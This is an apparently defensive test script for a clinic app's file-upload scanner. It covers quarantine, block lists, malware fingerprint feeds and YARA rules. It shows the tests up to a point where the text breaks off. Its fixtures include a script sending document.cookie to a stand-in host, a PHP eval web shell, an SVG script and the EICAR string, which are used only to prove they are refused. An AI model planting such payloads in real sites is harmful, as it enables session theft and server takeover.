// Upload scanning: quarantine, release, block, activity log and the known-malware list.
//
// Proves: the real type is read from the contents, not the name; programs, scripts, archives,
// macros and the EICAR test file are refused, and EICAR's fingerprint is blocked; PDFs lose
// their scripts; Office files with embedded objects are held; old .doc files pass without
// macros and are refused with them; the policy decides what each area accepts. Over the API:
// a message's clean file is delivered, a suspicious one held and a bad one refused; reviewers
// need the catalog permission; release delivers the file as a new message, re-checked first;
// block deletes the contents, keeps the fingerprint and refuses the same file again; the log is
// append-only and names who uploaded, released and blocked; stored files matching a newly
// published fingerprint are held and their downloads refused; patient documents are scanned.

const path = require('path');
const fs = require('fs');
const crypto = require('crypto');

const BACKEND = path.join(__dirname, '..', '..');
process.env.PORT = process.env.TEST_PORT || '4899';
process.env.NODE_ENV = 'development';
process.env.AC_JWT_S = process.env.AC_JWT_S || crypto.randomBytes(48).toString('base64');
process.env.AC_TK_S = process.env.AC_TK_S || process.env.AC_JWT_S;
process.env.AC_IDX_K = process.env.AC_IDX_K || crypto.randomBytes(32).toString('base64');
process.env.AC_PW_BREACH_CHECK = 'false';
process.env.FRONTEND_URL = 'https://app.example.test';
delete process.env.AC_ADMIN_EMAIL; delete process.env.AC_ADMIN_PHONE;
const BASE = `http://127.0.0.1:${process.env.PORT}`;

const notify = require(path.join(BACKEND, 'services/notificationService.js'));
notify.sendEmail = async () => ({ sent: true });
notify.sendWhatsAppTo = async () => {};
const pool = require(path.join(BACKEND, 'db.js'));
const bcrypt = require(path.join(BACKEND, '..', 'node_modules', 'bcryptjs'));
const { zipSync, strToU8 } = require(path.join(BACKEND, '..', 'node_modules', 'fflate'));
const CFB = require(path.join(BACKEND, '..', 'node_modules', 'cfb'));
const { PDFDocument, PDFName, PDFString } = require(path.join(BACKEND, '..', 'node_modules', 'pdf-lib'));
const { provisionTenant } = require(path.join(BACKEND, 'services/tenantProvisioning.js'));
require(path.join(BACKEND, 'server.js'));
const fsec = require(path.join(BACKEND, 'services/fileSecurity'));
const fingerprints = require(path.join(BACKEND, 'services/fileSecurity/fingerprints'));
const { makeTenantDb } = require(path.join(BACKEND, 'db/requestTenantDb'));

const results = [];
const check = (n, c) => results.push([n, !!c]);
const obj = (v) => v || {};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const api = async (method, url, token, body) => {
  const isForm = body instanceof FormData;
  const r = await fetch(BASE + '/api' + url, { method,
    headers: { ...(isForm ? {} : { 'Content-Type': 'application/json' }), ...(token ? { Authorization: `Bearer ${token}` } : {}) },
    body: body === undefined ? undefined : (isForm ? body : JSON.stringify(body)) });
  const t = await r.text(); let b = null; try { b = JSON.parse(t); } catch { b = t; }
  return { status: r.status, body: b };
};
const report = (err) => {
  let failed = 0;
  for (const [n, c] of results) { console.log(`  ${c ? 'ok  ' : 'FAIL'} ${n}`); if (!c) failed += 1; }
  if (err) { console.error(`\nSTOPPED: ${err.message || err}`); console.error(err); }
  else console.log(`\n${results.length - failed}/${results.length} checks passed.`);
  process.exit(err || failed ? 1 : 0);
};

// ── fixtures ─────────────────────────────────────────────────────────────────────────────
const EICAR = Buffer.from('X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*');
const CT = '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
  + '<Default Extension="xml" ContentType="application/xml"/>'
  + '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>';
const docx = (extra = {}, salt = '') => Buffer.from(zipSync({
  '[Content_Types].xml': strToU8(CT),
  'word/document.xml': strToU8(`<w:document xmlns:w="x"><w:body><w:p><w:r><w:t>Referral letter ${salt}</w:t></w:r></w:p></w:body></w:document>`),
  ...Object.fromEntries(Object.entries(extra).map(([k, v]) => [k, typeof v === 'string' ? strToU8(v) : v])),
}));
const oldDoc = (withMacros) => {
  const c = CFB.utils.cfb_new();
  CFB.utils.cfb_add(c, '/WordDocument', Buffer.from('word stream ' + crypto.randomBytes(8).toString('hex')));
  if (withMacros) CFB.utils.cfb_add(c, '/Macros/VBA/ThisDocument', Buffer.from('Attribute VB_Name'));
  return Buffer.from(CFB.write(c, { type: 'buffer' }));
};
const pdf = async (withScript, salt = '') => {
  const d = await PDFDocument.create(); d.addPage(); d.setTitle(`Lab report ${salt}`);
  if (withScript) {
    const js = d.context.obj({ Type: 'Action', S: 'JavaScript', JS: PDFString.of('app.alert(1)') });
    d.catalog.set(PDFName.of('OpenAction'), d.context.register(js));
  }
  return Buffer.from(await d.save({ useObjectStreams: false }));
};
const b64 = (buf) => buf.toString('base64');

(async () => {
  for (let i = 0; i < 40; i++) { try { await fetch(BASE + '/health'); break; } catch { await sleep(250); } }
  const RUN = crypto.randomBytes(3).toString('hex');
  const PW = 'A-Strong-Passphrase!23';
  const t = await provisionTenant(pool, { name: `FileSec ${RUN}` });
  const S = t.tenant.schema_name;
  const users = {};
  for (const role of ['admin', 'doctor', 'nurse']) {
    const email = `${role}_fs_${RUN}@example.com`;
    const { rows: [u] } = await pool.query(`INSERT INTO public.users (id,email,first_name,last_name,role,status,password_hash,practice_id,created_at)
      VALUES (gen_random_uuid(),$1,$2,'Tester',$3,'active',$4,$5,NOW()) RETURNING id`, [email, role[0].toUpperCase() + role.slice(1), role, await bcrypt.hash(PW, 12), t.practiceId]);
    await pool.query(`INSERT INTO public.memberships (user_id, practice_id, role, status) VALUES ($1,$2,$3,'active') ON CONFLICT DO NOTHING`, [u.id, t.practiceId, role]);
    users[role] = { id: u.id, token: obj((await api('POST', '/auth/login', null, { email, password: PW })).body).token };
  }
  const patient = crypto.randomUUID();
  await pool.query(`INSERT INTO ${S}.patients (id, first_name, last_name, mrn, date_of_birth) VALUES ($1,'Pat','Scan',$2,'1980-01-01')`, [patient, `MRN-FS-${RUN}`]);
  const db = makeTenantDb(pool, S);
  const actor = { id: users.admin.id, firstName: 'Admin', lastName: 'Tester', role: 'admin' };
  const scan = (bytes, fileName, area = 'messages') => fsec.scanUpload({ db, area, fileName, bytes, actor });

  // ── the scanner ─────────────────────────────────────────────────────────────────────
  const cleanPdf = await pdf(false, RUN);
  let r = await scan(cleanPdf, 'lab.pdf');
  check(`a plain PDF passes untouched (got ${r.verdict})`, r.verdict === 'clean' && r.bytes.equals(cleanPdf) && r.mime === 'application/pdf');
  r = await scan(await pdf(true, RUN), 'report.pdf');
  check(`a PDF that runs a script on opening is accepted with the script removed (${r.cleaned.join(', ')})`,
    r.verdict === 'clean' && r.cleaned.length > 0 && !r.bytes.toString('latin1').includes('JavaScript'));
  r = await scan(docx({}, RUN), 'letter.docx');
  check(`a macro-free .docx passes (got ${r.verdict}, ${r.type})`, r.verdict === 'clean' && r.type === 'docx');
  r = await scan(docx({ 'word/vbaProject.bin': 'vba' }, RUN), 'letter.docx');
  check(`a .docx carrying macros is refused (${r.reasons})`, r.verdict === 'refused' && /macros/i.test(r.reasons.join()));
  r = await scan(oldDoc(false), 'old.doc');
  check(`an old .doc without macros passes (got ${r.verdict}, ${r.type})`, r.verdict === 'clean' && r.type === 'doc');
  r = await scan(oldDoc(true), 'old.doc');
  check(`an old .doc with macros is refused (${r.reasons})`, r.verdict === 'refused' && /macros/i.test(r.reasons.join()));
  r = await scan(Buffer.from('<html><body><script>fetch("https://x.test/?c="+document.cookie)</script></body></html>'), 'notes.txt');
  check(`a web page renamed to .txt is refused by its content (${r.reasons})`, r.verdict === 'refused' && r.type === 'script');
  r = await scan(Buffer.concat([Buffer.from('MZ'), crypto.randomBytes(200)]), 'scan.pdf');
  check(`a program named .pdf is refused (${r.reasons})`, r.verdict === 'refused' && r.type === 'executable');
  r = await scan(cleanPdf, 'invoice.pdf.exe');
  check('a dangerous file name is refused whatever is inside', r.verdict === 'refused' && /\.exe/.test(r.reasons.join()));
  r = await scan(Buffer.from(zipSync({ 'a.txt': strToU8('hello') })), 'bundle.docx');
  check(`an archive is refused (${r.reasons})`, r.verdict === 'refused');
  r = await scan(EICAR, 'test.txt');
  check(`the EICAR test file is refused (${r.reasons})`, r.verdict === 'refused' && /EICAR/.test(r.reasons.join()));
  check('...and its fingerprint is blocked permanently',
    (await pool.query(`SELECT source FROM ${S}.file_blocklist WHERE sha256 = $1`, [fsec.sha256(EICAR)])).rows[0]?.source === 'scan');
  r = await scan(Buffer.from('Patient reports improved sleep.\nFollow-up in 2 weeks.\n'), 'note.txt', 'images');
  check('photo areas accept only JPEG and PNG', r.verdict === 'refused' && /not accepted here/.test(r.reasons.join()));
  r = await scan(Buffer.from('ISA*00*          *00*          *ZZ*X*ZZ*Y*261201*1200*^*00501*000000777*0*P*:~ST*835*0001~SE*1*0001~'), 'era.835', 'data_import');
  check(`a remittance file passes as data (got ${r.verdict}, ${r.type})`, r.verdict === 'clean');

  // Only the allowed types, by name as well as content.
  const textNote = Buffer.from(`Plain notes ${RUN}\nNothing else.\n`);
  r = await scan(textNote, 'notes.mp4');
  check(`a file whose name is not an allowed type is refused (${r.reasons})`, r.verdict === 'refused' && /\.mp4 are not accepted/.test(r.reasons.join()));
  r = await scan(textNote, 'notes.rtf');
  check('...including harmless-looking ones (.rtf)', r.verdict === 'refused');
  r = await scan(cleanPdf, 'scan.docx');
  check(`a name that does not match the content is refused (${r.reasons})`, r.verdict === 'refused' && /ends \.docx but the file is PDF/.test(r.reasons.join()));
  r = await scan(Buffer.from(`a,b\n1,${RUN}\n`), 'list.txt');
  check(`a CSV saved as .txt is accepted (got ${r.verdict})`, r.verdict === 'clean');
  r = await scan(cleanPdf, 'scan');
  check(`a name with no extension is judged by its content (got ${r.verdict})`, r.verdict === 'clean');
  const acc = await api('GET', '/file-security/accept', users.nurse.token);
  check(`any signed-in user can read what each area accepts (got ${acc.status})`, acc.status === 200
    && acc.body.areas.messages.extensions.includes('pdf') && !acc.body.areas.messages.extensions.includes('exe')
    && acc.body.areas.images.accept.includes('.png'));

  // ── policy ──────────────────────────────────────────────────────────────────────────
  const pol = await api('GET', '/file-security/policy', users.admin.token);
  check(`the policy lists areas, types and the always-refused list (got ${pol.status})`, pol.status === 200 && pol.body.installed
    && pol.body.policy.areas.find((a) => a.key === 'messages').allowed.includes('csv') && pol.body.policy.alwaysRefused.length > 3);
  const badType = await api('PUT', '/file-security/policy', users.admin.token, { allowed: { messages: ['pdf', 'exe'] } });
  check(`an unknown type is refused (got ${badType.status})`, badType.status === 400);
  const fixed = await api('PUT', '/file-security/policy', users.admin.token, { allowed: { images: ['pdf'] } });
  check(`fixed areas cannot be changed (got ${fixed.status})`, fixed.status === 400);
  const noCsv = await api('PUT', '/file-security/policy', users.admin.token, {
    allowed: { messages: ['pdf', 'jpeg', 'png', 'docx', 'doc', 'txt'] }, fingerprint_frequency: 'weekly' });
  check(`an admin narrows what messages accept (got ${noCsv.status})`, noCsv.status === 200);
  r = await scan(Buffer.from('name,dob\nPat,1980-01-01\nSam,1990-02-02\nAlex,1975-03-03\n'), 'list.csv');
  check(`...and a CSV is then refused in messages (${r.reasons})`, r.verdict === 'refused' && /not accepted here/.test(r.reasons.join()));
  const badFreq = await api('PUT', '/file-security/policy', users.admin.token, { fingerprint_frequency: 'hourly' });
  check('an unknown list frequency is refused', badFreq.status === 400);
  const nursePolicy = await api('PUT', '/file-security/policy', users.nurse.token, { recheck_on_release: false });
  check(`a nurse cannot change the policy (got ${nursePolicy.status})`, nursePolicy.status === 403);

  // ── messages over the API ───────────────────────────────────────────────────────────
  const th = await api('POST', '/messages/threads', users.admin.token, { subject: 'Referral', body: 'See attached.', patientId: patient,
    participants: [{ kind: 'user', id: users.doctor.id }] });
  const threadId = th.body && (th.body.id || (th.body.thread && th.body.thread.id));
  check(`a thread is started (got ${th.status})`, th.status === 201 && threadId);
  const embedded = docx({ 'word/embeddings/oleObject1.bin': crypto.randomBytes(64) }, RUN + 'emb');
  const send = await api('POST', `/messages/threads/${threadId}/messages`, users.doctor.token, { body: 'Three files.', attachments: [
    { fileName: 'lab.pdf', mimeType: 'text/html', contentBase64: b64(cleanPdf) },
    { fileName: 'referral.docx', mimeType: 'application/msword', contentBase64: b64(embedded) },
    { fileName: 'test.txt', mimeType: 'text/plain', contentBase64: b64(EICAR) },
  ] });
  check(`the message is sent (got ${send.status})`, send.status === 201);
  check('...the document with an embedded object is held for review', obj(send.body).held?.length === 1 && /security review/.test(send.body.held[0].message));
  check('...the test file is refused, with the reason', obj(send.body).refused?.length === 1 && /blocked permanently|EICAR/.test(send.body.refused[0].message));
  const atts = (await pool.query(`SELECT a.id, a.mime_type, a.file_name FROM ${S}.message_attachments a JOIN ${S}.messages m ON m.id = a.message_id WHERE m.thread_id = $1`, [threadId])).rows;
  check(`...only the clean PDF is stored, as the type it really is (${atts.map((a) => `${a.file_name}:${a.mime_type}`)})`,
    atts.length === 1 && atts[0].mime_type === 'application/pdf');
  check('...and its fingerprint is remembered', (await pool.query(`SELECT count(*)::int n FROM ${S}.file_fingerprints WHERE ref_id = $1`, [atts[0].id])).rows[0].n === 1);
  const dl = await fetch(`${BASE}/api/messages/attachments/${atts[0].id}`, { headers: { Authorization: `Bearer ${users.admin.token}` } });
  check('downloads are served as attachments with nosniff', dl.status === 200 && /attachment/.test(dl.headers.get('content-disposition')) && dl.headers.get('x-content-type-options') === 'nosniff');

  // ── reviewer permission ─────────────────────────────────────────────────────────────
  const nurseQ = await api('GET', '/file-security/quarantine', users.nurse.token);
  check(`a nurse without the permission cannot see the quarantine (got ${nurseQ.status})`, nurseQ.status === 403);
  const meNurse = await api('GET', '/auth/me', users.nurse.token);
  check('...and is not offered the page', meNurse.body && meNurse.body.fileSecurityReviewer === false);
  await pool.query(`INSERT INTO ${S}.module_permissions (module, role_name, resource, can_view, can_approve) VALUES ('security','nurse','file_quarantine', true, true)`);
  const meNurse2 = await api('GET', '/auth/me', users.nurse.token);
  check('granting Security / File quarantine in the catalog offers the page', meNurse2.body && meNurse2.body.fileSecurityReviewer === true);
  const q = await api('GET', '/file-security/quarantine', users.nurse.token);
  const heldItem = obj(q.body).items?.find((i) => i.file_name === 'referral.docx');
  check(`...and shows the held file with who sent it (got ${q.status})`, q.status === 200 && heldItem && heldItem.uploaded_by_name === 'Doctor Tester'
    && /embedded objects/.test(heldItem.reasons.join()) && heldItem.content_ciphertext === undefined);
  const access = await api('GET', '/file-security/access', users.nurse.token);
  check('the access check reports view and approve, not policy edit', access.body && access.body.view && access.body.approve && !access.body.policyEdit);

  // ── release ─────────────────────────────────────────────────────────────────────────
  const rel = await api('POST', `/file-security/quarantine/${heldItem.id}/release`, users.nurse.token, { note: 'Known referral template' });
  check(`a reviewer releases the held file (got ${rel.status} ${JSON.stringify(rel.body).slice(0, 120)})`, rel.status === 200 && rel.body.status === 'released');
  const delivered = (await pool.query(`SELECT a.file_name, m.message_type FROM ${S}.message_attachments a JOIN ${S}.messages m ON m.id = a.message_id WHERE m.thread_id = $1 AND a.file_name = 'referral.docx'`, [threadId])).rows;
  check('...it arrives in the conversation as a new message', delivered.length === 1);
  const again = await api('POST', `/file-security/quarantine/${heldItem.id}/release`, users.nurse.token, {});
  check('...and cannot be released twice', again.status === 409);

  // ── block ───────────────────────────────────────────────────────────────────────────
  const emb2 = docx({ 'word/embeddings/oleObject1.bin': crypto.randomBytes(64) }, RUN + 'blk');
  const send2 = await api('POST', `/messages/threads/${threadId}/messages`, users.doctor.token, { body: 'Another.', attachments: [
    { fileName: 'second.docx', mimeType: 'application/octet-stream', contentBase64: b64(emb2) }] });
  const id2 = (await pool.query(`SELECT id FROM ${S}.file_quarantine WHERE file_name = 'second.docx'`)).rows[0]?.id;
  check('a second suspicious file is held', send2.status === 201 && id2);
  const blk = await api('POST', `/file-security/quarantine/${id2}/block`, users.admin.token, { note: 'Not expected from this sender' });
  check(`an admin blocks it (got ${blk.status})`, blk.status === 200 && blk.body.status === 'blocked');
  const row2 = (await pool.query(`SELECT status, content_ciphertext, reviewed_by_name FROM ${S}.file_quarantine WHERE id = $1`, [id2])).rows[0];
  check('...its contents are deleted and the reviewer recorded', row2.status === 'blocked' && row2.content_ciphertext === null && row2.reviewed_by_name === 'Admin Tester');
  const blockedList = await api('GET', '/file-security/blocked', users.admin.token);
  const bl = obj(blockedList.body).items?.find((b) => b.file_name === 'second.docx');
  check('...it is on the Blocked list with uploader, blocker and reason', bl && bl.uploaded_by_name === 'Doctor Tester' && bl.blocked_by_name === 'Admin Tester' && /Not expected/.test(bl.reason));
  const send3 = await api('POST', `/messages/threads/${threadId}/messages`, users.doctor.token, { body: 'Retry.', attachments: [
    { fileName: 'renamed.docx', contentBase64: b64(emb2) }] });
  check('...and the same file is refused if sent again', send3.status === 201 && /blocked permanently/.test(obj(send3.body).refused?.[0]?.message || ''));

  // ── re-check on release ─────────────────────────────────────────────────────────────
  const emb3 = docx({ 'word/embeddings/oleObject1.bin': crypto.randomBytes(64) }, RUN + 'rc');
  await api('POST', `/messages/threads/${threadId}/messages`, users.doctor.token, { body: 'Third.', attachments: [{ fileName: 'third.docx', contentBase64: b64(emb3) }] });
  const id3 = (await pool.query(`SELECT id FROM ${S}.file_quarantine WHERE file_name = 'third.docx'`)).rows[0]?.id;
  await pool.query("INSERT INTO public.malware_fingerprints (sha256, source, signature) VALUES ($1, 'test', 'Test.Family') ON CONFLICT DO NOTHING", [fsec.sha256(emb3)]);
  const rel3 = await api('POST', `/file-security/quarantine/${id3}/release`, users.admin.token, {});
  check(`a held file that has since become known malware is blocked on release, not delivered (got ${rel3.status})`, rel3.status === 409 && /blocked/.test(obj(rel3.body).error || ''));
  check('...and it is on the blocklist', (await pool.query(`SELECT count(*)::int n FROM ${S}.file_blocklist WHERE sha256 = $1`, [fsec.sha256(emb3)])).rows[0].n === 1);

  // ── new fingerprints against stored files ───────────────────────────────────────────
  const storedSha = fsec.sha256(cleanPdf);
  await pool.query("INSERT INTO public.malware_feed_runs (source, status, finished_at) VALUES ('test', 'ok', now())"); // the list is fresh: no download
  await pool.query(`UPDATE ${S}.file_scan_settings SET last_compare_at = now() - interval '1 minute'`);
  await pool.query("INSERT INTO public.malware_fingerprints (sha256, source, signature) VALUES ($1, 'test', 'Late.Detection') ON CONFLICT DO NOTHING", [storedSha]);
  const job = await fingerprints.runForPractice(pool, db, { force: true });
  check(`the nightly check finds a stored file that matches a new fingerprint (got ${JSON.stringify(job).slice(0, 120)})`, job.status === 'ok' && job.matched === 1);
  const matchItem = (await pool.query(`SELECT * FROM ${S}.file_quarantine WHERE origin = 'fingerprint_match' AND sha256 = $1`, [storedSha])).rows[0];
  check('...it appears in Quarantine', matchItem && matchItem.status === 'quarantined');
  const dlHeld = await fetch(`${BASE}/api/messages/attachments/${atts[0].id}`, { headers: { Authorization: `Bearer ${users.admin.token}` } });
  check(`...and its download is refused while held (got ${dlHeld.status})`, dlHeld.status === 423);
  await api('POST', `/file-security/quarantine/${matchItem.id}/block`, users.admin.token, { note: 'Confirmed malware' });
  const dlBlocked = await fetch(`${BASE}/api/messages/attachments/${atts[0].id}`, { headers: { Authorization: `Bearer ${users.admin.token}` } });
  check(`...and gone once blocked (got ${dlBlocked.status})`, dlBlocked.status === 410);
  const notDue = await fingerprints.runForPractice(pool, db);
  check(`the list is not refreshed again before the practice's schedule says so (got ${notDue.status})`, notDue.status === 'not_due');
  check('the feed parser reads one fingerprint per line and skips comments',
    fingerprints.parseFeed('# header\n' + 'a'.repeat(64) + '\n\n"' + 'B'.repeat(64) + '"\nnot-a-hash\n').join() === ['a'.repeat(64), 'b'.repeat(64)].join());

  // The current abuse.ch export: a CSV (header as a "#" comment), possibly zipped.
  const h1 = 'c'.repeat(64); const h2 = 'D'.repeat(64);
  const csv = '################\n# MalwareBazaar recent\n# "first_seen_utc","sha256_hash","md5_hash","sha1_hash","reporter","file_name","file_type_guess","mime_type","signature","clamav"\n'
    + `"2026-12-16 10:00:00", "${h1}", "${'1'.repeat(32)}", "${'2'.repeat(40)}", "someone", "a, b.exe", "exe", "application/x-dosexec", "AgentTesla", "n/a"\n`
    + `"2026-12-16 10:01:00", "${h2}", "${'3'.repeat(32)}", "${'4'.repeat(40)}", "someone", "x.dll", "dll", "application/x-dosexec", "n/a", "n/a"\n`;
  const parsed = fingerprints.parseFeedEntries(csv);
  check(`the feed parser reads MalwareBazaar's CSV, with signatures (${JSON.stringify(parsed).slice(0, 90)})`,
    parsed.length === 2 && parsed[0].sha256 === h1 && parsed[0].signature === 'AgentTesla' && parsed[1].sha256 === h2.toLowerCase() && parsed[1].signature === null);
  const saved = { url: process.env.MALWARE_FEED_URL, key: process.env.MALWARE_FEED_AUTH_KEY };
  delete process.env.MALWARE_FEED_URL; delete process.env.MALWARE_FEED_AUTH_KEY;
  check('without a key it says to get one, and downloads nothing', /MALWARE_FEED_AUTH_KEY is not set/.test(fingerprints.feedUrl().error || ''));
  process.env.MALWARE_FEED_AUTH_KEY = 'k3y/with space';
  check('the key goes in the export address', fingerprints.feedUrl().url === 'https://mb-api.abuse.ch/v2/files/exports/k3y%2Fwith%20space/recent.csv');
  const zipped = Buffer.from(require('fflate').zipSync({ 'recent.csv': new Uint8Array(Buffer.from(csv)) }));
  let askedFor = null;
  const zr = await fingerprints.refreshList(pool, { force: true, fetch: async (u) => { askedFor = u; return zipped; } });
  const sigRow = (await pool.query('SELECT signature FROM public.malware_fingerprints WHERE sha256 = $1', [h1])).rows[0];
  check(`a zipped download is unpacked and stored with its signatures (got ${JSON.stringify(zr)})`, zr.status === 'ok' && zr.downloaded === 2 && sigRow && sigRow.signature === 'AgentTesla' && /exports\/k3y/.test(askedFor));
  const bad = await fingerprints.refreshList(pool, { force: true, fetch: async () => { const e = new Error('x'); e.response = { status: 410 }; throw e; } });
  check(`a retired address is explained (${bad.message})`, bad.status === 'failed' && /no longer at that address/.test(bad.message));
  const leak = await fingerprints.refreshList(pool, { force: true, fetch: async () => { throw new Error('connect failed for /exports/k3y/with space/'); } });
  check('the key never appears in a failure message', !/k3y\/with space/.test(leak.message));
  await pool.query('DELETE FROM public.malware_fingerprints WHERE sha256 = ANY($1)', [[h1, h2.toLowerCase()]]);
  if (saved.url !== undefined) process.env.MALWARE_FEED_URL = saved.url;
  if (saved.key !== undefined) process.env.MALWARE_FEED_AUTH_KEY = saved.key; else delete process.env.MALWARE_FEED_AUTH_KEY;

  // ── patient documents ───────────────────────────────────────────────────────────────
  const fd = new FormData();
  fd.append('patientId', patient); fd.append('title', 'Discharge letter');
  fd.append('file', new Blob([docx({ 'word/embeddings/oleObject1.bin': crypto.randomBytes(32) }, RUN + 'mr')]), 'discharge.docx');
  const mr = await api('POST', '/medical-records/with-file', users.admin.token, fd);
  check(`a patient document with an embedded object is held (got ${mr.status})`, mr.status === 202 && mr.body.held === true);
  const fd2 = new FormData();
  fd2.append('patientId', patient);
  fd2.append('file', new Blob([Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')]), 'scan.txt');
  const mr2 = await api('POST', '/medical-records/with-file', users.admin.token, fd2);
  check(`a disguised SVG is refused (got ${mr2.status})`, mr2.status === 422);
  const relMr = await api('POST', `/file-security/quarantine/${mr.body.quarantineId}/release`, users.admin.token, {});
  check(`releasing it files the document to the patient's records (got ${relMr.status})`, relMr.status === 200
    && (await pool.query(`SELECT count(*)::int n FROM ${S}.medical_records WHERE patient_id = $1 AND title = 'Discharge letter'`, [patient])).rows[0].n === 1);

  // ── community rules (licence-checked YARA Forge subset) ─────────────────────────────
  const engines = require(path.join(BACKEND, 'services/fileSecurity/engines'));
  const shell = Buffer.from('<?php @eval($_POST["cmd"]); ?>\n');
  const t0 = Date.now();
  const cm = await engines.yara(shell, { community: true });
  const firstLoadMs = Date.now() - t0;
  const hit = (cm || []).find((m) => m.source === 'community');
  check(`the community rules load and recognise a web shell (${hit ? hit.rule : 'no match'}, first load ${firstLoadMs} ms)`, !!hit && hit.action === 'hold');
  check('...naming the rule author, as the Detection Rule License asks', !!hit && /rule by /.test(hit.description) && !!hit.author);
  const t1 = Date.now();
  await engines.yara(crypto.randomBytes(1_000_000), { community: true });
  const warmMs = Date.now() - t1;
  check(`...and a 1 MB file scans quickly once loaded (${warmMs} ms)`, warmMs < 1500);
  check('without them, only the built-in rules run', !((await engines.yara(shell, { community: false })) || []).some((m) => m.source === 'community'));
  const info = engines.communityInfo();
  check(`the rule credits list each set and licence (${info && info.rules} rules)`, info && info.rules > 1000
    && info.sets.every((x) => /Detection Rule License 1\.1|BSD|Apache|MIT/.test(x.licence)));
  // A PDF carrying a web shell after its end marker is held for review, not delivered.
  const shellPdf = Buffer.concat([await pdf(false, RUN + 'shell'), Buffer.from('\n'), shell]);
  const heldShell = await scan(shellPdf, 'results.pdf');
  check(`a document matching a community rule is held (got ${heldShell.verdict}: ${(heldShell.reasons || []).join('; ').slice(0, 120)})`,
    heldShell.verdict === 'quarantined' && heldShell.reasons.some((r) => /Community malware rule/.test(r)));
  const pol0 = await api('PUT', '/file-security/policy', users.admin.token, { community_rules_enabled: false });
  const pol1 = await api('GET', '/file-security/policy', users.admin.token);
  check(`the community rules can be switched off (${pol0.status})`, pol0.status === 200 && pol1.body.settings.community_rules_enabled === false && pol1.body.community && pol1.body.community.rules > 0);
  const shellPdf2 = Buffer.concat([await pdf(false, RUN + 'shell2'), Buffer.from('\n'), shell]);
  const passShell = await scan(shellPdf2, 'results2.pdf');
  check(`...and then they no longer hold files (got ${passShell.verdict})`, passShell.verdict !== 'quarantined' || !passShell.reasons.some((r) => /Community/.test(r)));
  await api('PUT', '/file-security/policy', users.admin.token, { community_rules_enabled: true });

  // ── blocking deletes every stored copy, including cloud copies ─────────────────────
  const cloudStorage = require(path.join(BACKEND, 'services/cloudBackupStorage.js'));
  const realDelete = cloudStorage.deleteFile;
  const deleted = [];
  cloudStorage.deleteFile = async (_db, provider, fileId) => { deleted.push(`${provider}:${fileId}`); return fileId === 'gone' ? 'not_found' : 'deleted'; };
  const storedPdf = await pdf(false, RUN + 'cloud');
  const fd3 = new FormData();
  fd3.append('patientId', patient); fd3.append('title', 'Cloud copy letter');
  fd3.append('file', new Blob([storedPdf]), 'cloud-letter.pdf');
  const mr3 = await api('POST', '/medical-records/with-file', users.admin.token, fd3);
  check(`a clean patient document is stored (got ${mr3.status})`, mr3.status === 201);
  const rec3 = (await pool.query(`SELECT id, attachments FROM ${S}.medical_records WHERE title = 'Cloud copy letter'`)).rows[0];
  const atts3 = rec3.attachments.map((a) => ({ ...a, cloudStorage: [{ provider: 'google_drive', fileId: 'drive-1' }, { provider: 'onedrive', fileId: 'gone' }] }));
  await pool.query(`UPDATE ${S}.medical_records SET attachments = $1 WHERE id = $2`, [JSON.stringify(atts3), rec3.id]);
  const localFile = path.join(BACKEND, atts3[0].path);
  check('...with a file on disk', fs.existsSync(localFile));
  // A later rule (here: the known-malware list) flags the stored file; the reviewer blocks it.
  await pool.query(`UPDATE ${S}.file_scan_settings SET last_compare_at = now() - interval '1 minute'`);
  await pool.query("INSERT INTO public.malware_fingerprints (sha256, source, signature) VALUES ($1, 'test', 'Late.Cloud') ON CONFLICT DO NOTHING", [fsec.sha256(storedPdf)]);
  await fingerprints.runForPractice(pool, db, { force: true });
  const cloudItem = (await pool.query(`SELECT id FROM ${S}.file_quarantine WHERE origin = 'fingerprint_match' AND sha256 = $1`, [fsec.sha256(storedPdf)])).rows[0];
  const blkCloud = await api('POST', `/file-security/quarantine/${cloudItem.id}/block`, users.admin.token, { note: 'Remove everywhere' });
  check(`blocking it reports the stored copies removed (got ${blkCloud.status} ${obj(blkCloud.body).message})`, blkCloud.status === 200 && /cloud cop/.test(obj(blkCloud.body).message || ''));
  check('...the local file is deleted', !fs.existsSync(localFile));
  check(`...each cloud copy is deleted (${deleted.join(',')})`, deleted.includes('google_drive:drive-1') && deleted.includes('onedrive:gone'));
  const rec3After = (await pool.query(`SELECT attachments FROM ${S}.medical_records WHERE id = $1`, [rec3.id])).rows[0].attachments[0];
  check('...and the record notes it, with no cloud copies left', rec3After.blockedBySecurity && rec3After.cloudStorage.length === 0
    && rec3After.blockedBySecurity.cloud.every((c) => ['deleted', 'not_found'].includes(c.outcome)));
  const blkEv = (await pool.query(`SELECT detail FROM ${S}.file_scan_events WHERE event = 'blocked' AND quarantine_id = $1`, [cloudItem.id])).rows[0];
  check('...and the activity log lists what was removed', blkEv && Array.isArray(blkEv.detail.removed) && blkEv.detail.removed[0].result.cloud.length === 2);
  // A copy that could not be deleted is still never served.
  cloudStorage.deleteFile = async () => { throw new Error('provider offline'); };
  const storedPdf2 = await pdf(false, RUN + 'cloud2');
  const fd4 = new FormData();
  fd4.append('patientId', patient); fd4.append('title', 'Cloud copy two');
  fd4.append('file', new Blob([storedPdf2]), 'cloud-two.pdf');
  await api('POST', '/medical-records/with-file', users.admin.token, fd4);
  const rec4 = (await pool.query(`SELECT id, attachments FROM ${S}.medical_records WHERE title = 'Cloud copy two'`)).rows[0];
  await pool.query(`UPDATE ${S}.medical_records SET attachments = $1 WHERE id = $2`,
    [JSON.stringify(rec4.attachments.map((a) => ({ ...a, cloudStorage: [{ provider: 'google_drive', fileId: 'drive-stuck' }] }))), rec4.id]);
  // Blocked automatically: the same file is uploaded again after its fingerprint becomes known malware.
  await pool.query("INSERT INTO public.malware_fingerprints (sha256, source, signature) VALUES ($1, 'test', 'Late.Stuck') ON CONFLICT DO NOTHING", [fsec.sha256(storedPdf2)]);
  const fd5 = new FormData();
  fd5.append('patientId', patient); fd5.append('file', new Blob([storedPdf2]), 'again.pdf');
  const againMr = await api('POST', '/medical-records/with-file', users.admin.token, fd5);
  check(`re-uploading a file that is now known malware is refused (got ${againMr.status})`, againMr.status === 422);
